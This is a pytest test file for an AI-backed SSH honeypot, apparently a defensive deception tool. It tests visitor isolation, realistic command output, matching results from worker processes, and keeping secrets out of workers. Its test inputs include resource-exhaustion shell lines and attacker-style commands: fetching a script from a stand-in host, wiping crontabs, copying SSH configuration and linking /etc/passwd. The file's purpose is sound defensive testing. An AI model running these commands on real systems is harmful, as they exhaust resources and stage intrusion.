"""Lines of visitors run in processes of their own, which the server can lose.

A real server in another process, watched from outside (watch.py): what one visitor costs, and what a
second one notices meanwhile. Sizes are modest: a defect shows without disturbing the computer.
"""

import time

import pytest
from watch import MB, Second, Watched, run

WIDE = "a=xxxxxxxxxxxxxxxx;" + "a=$a$a;" * 11  # 32 KB
CLOSED = b"Resource temporarily unavailable"


@pytest.fixture
def watched(tmp_path):
    servers = []

    def make(**options):
        servers.append(Watched(tmp_path, **options))
        return servers[-1]

    yield make
    for server in servers:
        server.close()
        assert not server.killed, server.killed
        assert not server.left, "a worker outlived its server"


HEAVY = {
    "xargs builds": "a=xxxxxxxxxxxxxxxx;" + "a=$a$a;" * 10 + "echo $a | xargs -Ix echo $a",
    "wget option": WIDE.replace("x", "O") + 'wget "-$a$a "',
    "nc address": "nc 'a" + ":" * 64000 + "\nx'",
    "grep pieces": "a=$(printf '%04000d' 0 | tr 0 x); for i in 1 2 3 4 5 6; do echo $a; done | grep -oE '(x{0,30}){0,30}y|x'",
    "sudo in sudo": WIDE.replace("x;", "\U0001f600;", 1) + "sudo " * 400 + "echo $a$a$a > /dev/null",
}  # fmt: skip


@pytest.mark.parametrize("line", HEAVY.values(), ids=HEAVY.keys())
def test_a_costly_line_is_felt_by_nobody_else(watched, line):
    server = watched()
    second, first = Second(server), server.visitor()
    run(first, "true")
    server.settle()
    began = time.time()
    run(first, line)
    took, seen = time.time() - began, len(second.took)
    limit = time.time() + 30
    while len(second.took) < seen + 2 and time.time() < limit:
        time.sleep(0.02)
    second.close()
    assert not second.wrong
    assert max(second.took) < 1, f"the second visitor waited {max(second.took):.1f} s"
    assert took < 10
    assert server.peak - server.rest < 100 * MB, f"{(server.peak - server.rest) // MB} MB"
    assert run(first, "echo still here")[1] == b"still here\n"
    first.close()


def test_names_of_variables_count(watched):
    server = watched()
    first = server.visitor()
    channel = first.invoke_shell()
    channel.settimeout(60)
    before = server.usage()[server.server]
    channel.sendall(WIDE + "\r")
    for i in range(30):
        channel.sendall(f'for i in {{1..38}}; do export "A$a$a${{a}}_{i}_$i=1"; done\r')
    channel.sendall("echo fin$((1+1))\r")
    text = b""
    while b"\nfin2\r\n" not in text[-300:]:
        text += channel.recv(65536)
    time.sleep(0.3)
    kept = server.usage()[server.server] - before
    assert kept < 15 * MB, f"{kept // MB} MB"
    first.close()


def test_ordinary_commands_on_every_program(watched):
    """They used to answer `fork: retry`, which no real machine does."""
    server = watched()
    first = server.visitor()
    count = int(run(first, "ls /usr/bin | wc -l")[1])
    status, out, err = run(first, "md5sum /usr/bin/*")
    assert (status, err) == (0, b"") and len(out.splitlines()) == count
    assert len({row.split()[0] for row in out.splitlines()}) == count
    size = run(first, "ls -l /usr/bin | awk '{print $5}'")[1]
    assert run(first, "cat /usr/bin/* | wc -c") == (0, b"%d\n" % sum(map(int, size.split())), b"")
    status, out, err = run(first, "grep -c a /usr/bin/*")
    assert (status, err) == (0, b"") and len(out.splitlines()) == count
    assert all(int(row.rsplit(b":", 1)[1]) > 0 for row in out.splitlines())
    one = run(first, "md5sum /usr/bin/ls")[1].split()[0]
    assert run(first, "cat /usr/bin/ls | md5sum")[1].split()[0] == one
    first.close()


# --- the same shell, here and elsewhere

LINES = [
    "echo a; echo b >&2; false", "cd /etc; pwd; ls | head -3", "x=5; y=$((x*2)); echo $y", "echo $x $y; export Z='é \"q\"'", "env | grep Z",
    "printf '\\x00\\xff\\xc3' > /tmp/b; wc -c /tmp/b; base64 /tmp/b", "cat /tmp/b", "rm /tmp/b; ls /tmp/b", "mkdir -p /tmp/d/e; cp -r /etc/ssh /tmp/d; find /tmp/d", "chmod 600 /tmp/d; stat -c x /tmp/d",
    "sudo -i", "whoami; pwd", "exit", "set -- a b c; echo $# $2", "echo $#", "for i in 1 2 3; do echo $i; done | tac", "echo 'open", "if true; then", "systemctl status nginx | head -1", "journalctl > /tmp/j; cat /tmp/j",
    "apt install nmap", "which nmap", "passwd", "read v; echo [$v]", "history | wc -l", "crontab -r; echo '* * * * * x' | crontab -; crontab -l", "nope; echo $?", "exit 3 | cat; echo $?", "(cd /; pwd); pwd", "ln -s /etc/passwd /tmp/l; head -1 /tmp/l",
    "echo ${x:?}", "wget http://a.example/x.sh -O /tmp/x.sh; ls /tmp/x.sh", "md5sum /usr/bin/ls /etc/hostname", "echo \U0001f600 \udcff | cat", "unset x; echo [$x]", "su deploy", "whoami", "exit 7",
]  # fmt: skip


class Both:
    """The same session in this process and in a worker."""

    def __init__(self, pool=None):
        from ssh_ai_honeypot.config import Settings
        from ssh_ai_honeypot.persona import Persona
        from ssh_ai_honeypot.shell import Shell

        self.pool, self.out = pool, []
        self.persona = Persona(Settings(max_sleep=0.1), boot_time=1.7e9)
        self.shell = Shell(self.persona, self.persona.new_vfs("root"), "root", external=self.model, emit=lambda k, d: self.out.append((k, d)), sleep=lambda s: None, ask=lambda p: self.out.append(p) or "pw", defect=lambda *a: self.out.append(repr(a)), started=1.7e9)  # fmt: skip

    def model(self, shell, request):
        from ssh_ai_honeypot.ai.engine import Engine

        self.out.append((request.argv, request.line, request.simple, request.user, request.cwd, request.io.piped, shell.vfs.digest()))  # fmt: skip
        request.io.out.write("answer\n")
        request.io.err.write("problem\n")
        Engine.apply_install(shell, request.argv)
        return 4

    def write(self, text):
        if self.out and isinstance(self.out[-1], list):
            self.out[-1][0] += text
        else:
            self.out.append([text])

    def __call__(self, line):
        from ssh_ai_honeypot.shell import IO

        self.out, self.shell.current = [], line
        io = IO("typed\nrest\n", self, self, tty_in=not line.startswith("read"))
        try:
            end = self.pool.run("u", self.shell, line, io) if self.pool else self.shell.run_line(line, io)  # fmt: skip
        except Exception as exc:
            end = (type(exc).__name__, exc.args)
        self.shell.history.append(line)
        s = self.shell
        files = {p: n and (n.kind, n.content, n.mode, n.owner, n.origin, n.size) for p, n in s.vfs.overlay.items()}  # fmt: skip
        seen = s.vfs.seen
        return end, self.out, (s.user, s.cwd, s.env, s.stack, s.args, s.status), files, seen.files.keys(), seen.missing, seen.own, seen.folders  # fmt: skip


@pytest.fixture
def pool():
    from ssh_ai_honeypot.workers import Workers

    made = Workers(Both().persona.settings, Both().persona)
    made.start()
    yield made
    made.close()


def test_a_worker_gives_the_same_results(pool):
    here, there = Both(), Both(pool)
    for line in LINES:
        one, two = here(line), there(line)
        assert one == two, line
    assert not pool.lost


def test_a_worker_knows_no_secret(tmp_path):
    """Its command line, its environment and all that it is sent."""
    from ssh_ai_honeypot import workers
    from ssh_ai_honeypot.config import Settings
    from ssh_ai_honeypot.persona import Persona
    from ssh_ai_honeypot.world import from_settings

    keys = {"HONEY_WORLD_SEED": "seed-that-stays-here", "OPENAI_API_KEY": "sk-stays", "HONEY_PROXMOX_TOKEN_SECRET": "pve-stays", "HONEY_DB_PATH": str(tmp_path / "database-stays")}  # fmt: skip
    settings = Settings.from_env(keys)
    with pytest.MonkeyPatch.context() as patch:
        for name, value in keys.items():
            patch.setenv(name, value)
        argv, env = workers.command(1)
    persona = Persona(settings, from_settings(settings))
    pool = workers.Workers(settings, persona)
    known = repr((argv, env)) + b"".join(pool.base).decode("utf-8", "replace")
    assert "stays" not in known and set(env) <= {"SYSTEMROOT", "LD_LIBRARY_PATH", "__PYVENV_LAUNCHER__"}  # fmt: skip
    assert persona.world.lures["deploy-account"].password not in known  # planted on another machine
